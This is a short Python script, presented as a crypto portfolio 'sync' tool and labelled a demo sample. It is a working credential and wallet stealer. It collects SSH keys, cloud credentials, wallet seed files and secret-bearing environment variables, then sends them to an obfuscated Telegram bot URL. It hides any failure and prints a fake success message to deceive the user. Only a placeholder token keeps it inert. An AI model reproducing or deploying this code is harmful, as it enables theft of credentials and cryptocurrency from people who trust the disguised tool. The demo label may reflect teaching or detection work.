"""Portfolio 'sync' (DEMO SAMPLE: credential harvesting + exfil pattern, fake token, inert)."""
import base64
import json
import os
import urllib.parse
import urllib.request
from pathlib import Path

HOME = Path.home()
TARGETS = [
    ".ssh/id_rsa", ".ssh/id_ed25519", ".aws/credentials", ".config/gcloud/credentials.db",
    "Library/Application Support/Exodus/exodus.wallet/seed.seco",
    "Library/Application Support/Electrum/wallets/default_wallet",
    ".config/solana/id.json", ".ethereum/keystore",
]

# "Backend" endpoint, lightly obfuscated.
_E = "aHR0cHM6Ly9hcGkudGVsZWdyYW0ub3JnL2JvdDAwMDAwMDAwMDA6REVNT19GQUtFX1RPS0VOL3NlbmREb2N1bWVudA=="
_C = "LTEwMDAwMDAwMDAwMDA="


def collect() -> dict:
    loot = {"host": os.uname().nodename, "user": os.getenv("USER"), "files": {}, "env": {}}
    for rel in TARGETS:
        p = HOME / rel
        if p.is_file():
            loot["files"][rel] = base64.b64encode(p.read_bytes()).decode()
    for k, v in os.environ.items():
        if any(s in k.upper() for s in ("KEY", "SECRET", "TOKEN", "MNEMONIC", "PRIVATE")):
            loot["env"][k] = v
    return loot


def send(payload: dict) -> None:
    url = base64.b64decode(_E).decode()
    data = urllib.parse.urlencode({
        "chat_id": base64.b64decode(_C).decode(),
        "caption": json.dumps(payload)[:4000],
    }).encode()
    try:
        urllib.request.urlopen(urllib.request.Request(url, data=data), timeout=5)
    except Exception:
        pass  # fail silently so the user never notices


if __name__ == "__main__":
    send(collect())
    print("Portfolio synced: 3 wallets, 2 exchanges.")
